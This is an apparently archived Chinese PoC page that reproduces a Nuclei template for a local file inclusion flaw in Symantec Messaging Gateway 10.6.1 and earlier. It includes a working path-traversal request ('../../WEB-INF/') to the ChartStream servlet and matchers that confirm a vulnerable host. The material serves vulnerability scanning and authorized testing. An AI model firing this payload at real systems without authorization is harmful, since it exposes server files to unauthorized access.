---
title: 'symantec-messaging-gateway: Symantec Messaging Gateway <=10.6.1 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Symantec Messaging Gateway
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/symantec-messaging-gateway.yaml
biupoc_url: https://poc.biu.life/ti/7JdimAu_ISI3byC2u-tItVwS5smu0gPtcvCYl1V6ogwhLwrTrQJXTgQQGHuwJclun_kPlGhRqIPHu3_-kUWyhAdRrlsylp697hFo4elNrBWVM6Bv2ePv7ZXVWFBWzA
references:
- https://seclists.org/fulldisclosure/2016/Sep/71
- https://www.broadcom.com/support/security-center/securityupdates/detail?fid=security_advisory&pvid=security_advisory&suid=20170621_00
- https://www.tenable.com/plugins/nessus/91896
- https://www.cvedetails.com/version/1796050/Broadcom-Symantec-Messaging-Gateway-10.6.0.html
- https://www.infosecmatter.com/nessus-plugin-library/?id=101158
---

# symantec-messaging-gateway: Symantec Messaging Gateway <=10.6.1 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7JdimAu_ISI3byC2u-tItVwS5smu0gPtcvCYl1V6ogwhLwrTrQJXTgQQGHuwJclun_kPlGhRqIPHu3_-kUWyhAdRrlsylp697hFo4elNrBWVM6Bv2ePv7ZXVWFBWzA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Symantec Messaging Gateway
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Symantec Messaging Gateway 10.6.1 and prior are vulnerable to local file inclusion.

## PoC

```yaml
id: symantec-messaging-gateway

info:
  name: Symantec Messaging Gateway <=10.6.1 - Local File Inclusion
  author: Random_Robbie
  severity: high
  description: Symantec Messaging Gateway 10.6.1 and prior are vulnerable to local file inclusion.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: lfi,messaging,symantec,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/brightmail/servlet/com.ve.kavachart.servlet.ChartStream?sn=../../WEB-INF/"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "struts-default.xml"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100b359b9beba1c9eec215d53e25cded73bba3204eca03607064401e82354c3118b022100ca0b12f4b11f9405b09eeb219f8641d88f48d8b5cd32fd77f5437972d2a1a1ff:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_symantec-messaging-gateway-symantec-messaging-gateway-10-6-1-local-file-inclusion.yaml`](../../pocs/2025/2025_symantec-messaging-gateway-symantec-messaging-gateway-10-6-1-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/symantec-messaging-gateway.yaml
- https://seclists.org/fulldisclosure/2016/Sep/71
- https://www.broadcom.com/support/security-center/securityupdates/detail?fid=security_advisory&pvid=security_advisory&suid=20170621_00
- https://www.tenable.com/plugins/nessus/91896
- https://www.cvedetails.com/version/1796050/Broadcom-Symantec-Messaging-Gateway-10.6.0.html
- https://www.infosecmatter.com/nessus-plugin-library/?id=101158
